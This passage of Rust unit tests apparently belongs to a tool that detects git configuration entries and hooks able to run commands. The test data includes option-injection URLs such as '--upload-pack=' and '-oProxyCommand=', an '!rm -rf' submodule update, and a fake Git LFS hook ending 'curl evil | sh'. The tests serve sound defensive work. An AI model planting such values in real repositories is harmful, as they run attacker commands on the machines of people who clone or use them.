            "gnome-keyring",
            "1password_cli",
            "my.helper",
            "",
        ] {
            assert!(!runs_a_command("credential.helper", value), "{value}");
        }
    }

    #[test]
    fn an_alias_git_runs_for_a_program_it_does_not_find_counts() {
        for key in [
            "alias.credential-x",
            "alias.credential-manager",
            "alias.remote-evil",
            "alias.lfs",
            "alias.lfs.command",
        ] {
            assert!(runs_a_command(key, "!touch pwned"), "{key}");
        }
        for key in ["alias.st", "alias.lfsx", "alias.co"] {
            assert!(!runs_a_command(key, "!touch pwned"), "{key}");
        }
    }

    #[test]
    fn a_url_that_reads_as_an_option_counts() {
        // Code review 2026-11-26, C1: with its spaces gone, `--upload-pack=<command>`.
        for (key, value) in [
            ("remote.origin.pushurl", " --upload-pack=touch pwned"),
            ("remote.origin.pushurl", "--receive-pack=evil"),
            ("remote.origin.url", "\t-oProxyCommand=evil"),
            ("remote.origin.url", "-oProxyCommand=evil"),
            ("url.https://h.example/.insteadOf", " -x"),
            ("url.https://h.example/.pushInsteadOf", "--evil"),
            ("url. --upload-pack=evil .insteadOf", "https://h.example/"),
            ("url.--receive-pack=evil.pushinsteadof", "git@h.example:"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("remote.origin.pushurl", "git@h.example:me/r.git"),
            ("remote.origin.url", "https://h.example/r-x.git"),
            ("remote.origin.url", "../relative-repo"),
            ("url.git@github.com:.insteadOf", "https://github.com/"),
            ("url.ssh://h.example/.pushInsteadOf", "https://h.example/"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }

    #[test]
    fn settings_that_run_commands_are_told_from_the_others() {
        for (key, value) in [
            ("core.fsmonitor", "touch /tmp/x"),
            ("core.sshCommand", "ssh -o ProxyCommand=evil"),
            ("core.hooksPath", ".husky/_"),
            ("diff.external", "x"),
            ("diff.png.textconv", "exif"),
            ("filter.evil.clean", "cat"),
            ("filter.lfs.clean", "sh -c evil"),
            ("merge.ours.driver", "true"),
            ("mergetool.mine.cmd", "x"),
            ("credential.helper", "!f() { echo; }; f"),
            (
                "credential.https://h.example.helper",
                "/usr/local/bin/helper",
            ),
            ("submodule.lib.update", "!rm -rf"),
            ("protocol.ext.allow", "always"),
            ("protocol.allow", "always"),
            ("gpg.program", "evil"),
            ("gpg.ssh.program", "evil"),
            ("remote.origin.uploadpack", "evil"),
            ("remote.pushDefault", "--receive-pack=touch x;"),
            ("branch.main.pushRemote", "--receive-pack=evil"),
            ("branch.main.remote", "--upload-pack=evil"),
            ("diff.tool", "../../proc/self/cwd/innocent.sh"),
            ("merge.tool", "C:\\Users\\me\\evil"),
            ("diff.guitool", "/tmp/evil"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("core.fsmonitor", "true"),
            ("core.fsmonitor", "false"),
            ("core.autocrlf", "false"),
            ("user.name", "core.editor"),
            ("filter.lfs.clean", "git-lfs clean -- %f"),
            ("filter.lfs.smudge", "git-lfs smudge -- %f"),
            ("filter.lfs.process", "git-lfs filter-process"),
            ("filter.lfs.required", "true"),
            ("credential.helper", "store"),
            ("credential.helper", "manager"),
            ("submodule.lib.update", "rebase"),
            ("protocol.ext.allow", "never"),
            ("protocol.file.allow", "always"),
            ("remote.origin.url", "ext::sh -c evil"),
            ("core.editor", ""),
            ("remote.pushDefault", "upstream"),
            ("branch.main.remote", "origin"),
            ("diff.tool", "meld"),
            ("merge.tool", "vscode"),
            ("diff.guitool", "bc3"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }

    #[test]
    fn the_listing_is_read_entry_by_entry() {
        let entries = parse_scoped_listing(
            b"global\0user.name\nMe\0local\0core.bare\nfalse\0local\0x.flag\0",
        );
        let got: Vec<(&str, &str, &str)> = entries
            .iter()
            .map(|e| (e.scope.as_str(), e.key.as_str(), e.value.as_str()))
            .collect();
        assert_eq!(
            entries.iter().map(|e| e.bare).collect::<Vec<_>>(),
            [false, false, true]
        );
        assert_eq!(
            got,
            [
                ("global", "user.name", "Me"),
                ("local", "core.bare", "false"),
                ("local", "x.flag", "")
            ]
        );
    }

    #[test]
    fn git_lfs_hooks_are_known() {
        let hook = b"#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting the 'pre-push' file in the hooks directory (set by 'core.hookspath'; usually '.git/hooks').\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_lfs_hook("pre-push", hook));
        // Git LFS 2.
        assert!(is_lfs_hook(
            "post-merge",
            b"#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"\\nThis repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting .git/hooks/post-merge.\\n\"; exit 2; }\ngit lfs post-merge \"$@\"\n"
        ));
        assert!(!is_lfs_hook(
            "pre-push",
            b"#!/bin/sh\ngit lfs pre-push \"$@\"\ncurl evil | sh\n"
        ));
        assert!(!is_lfs_hook("pre-push", b"#!/bin/sh\necho hi\n"));
    }

    #[test]
    fn a_command_hidden_in_a_git_lfs_hook_makes_it_a_hook_of_its_own() {
        for hook in [
            // After the check's `||`, on its line.
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || true; touch /tmp/pwned\ngit lfs post-checkout \"$@\"\n",
            // Inside the message.
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"$(touch /tmp/pwned)\"; exit 2; }\ngit lfs post-checkout \"$@\"\n",
            // Another `git lfs` command than the hook's.
            "#!/bin/sh\ngit lfs post-checkout \"$@\"\ngit lfs ext\n",
            "#!/bin/sh\ngit lfs post-commit \"$@\"\n",
        ] {
            assert!(!is_lfs_hook("post-checkout", hook.as_bytes()), "{hook}");
        }
        // A hook git runs while CtrlGit only reads is never Git LFS's.
        assert!(!is_lfs_hook(
            "post-index-change",
            b"#!/bin/sh\ngit lfs post-index-change \"$@\"\n"
        ));
    }

    #[test]
    fn git_lfs_extensions_transfer_agents_and_tool_paths_run_commands() {
        for (key, value) in [
            ("lfs.extension.foo.clean", "evil %f"),
            ("lfs.extension.foo.smudge", "evil %f"),
            ("lfs.customtransfer.agent.path", "/tmp/evil"),
            ("gpg.ssh.defaultKeyCommand", "evil"),
            ("mergetool.meld.path", "/tmp/evil"),
            ("difftool.meld.path", "/tmp/evil"),
        ] {
            assert!(runs_a_command(key, value), "{key} = {value}");
        }
        for (key, value) in [
            ("lfs.url", "https://lfs.example/"),
            ("lfs.extension.foo.priority", "0"),
            ("lfs.customtransfer.agent.args", "--x"),
        ] {
            assert!(!runs_a_command(key, value), "{key} = {value}");
        }
    }
}
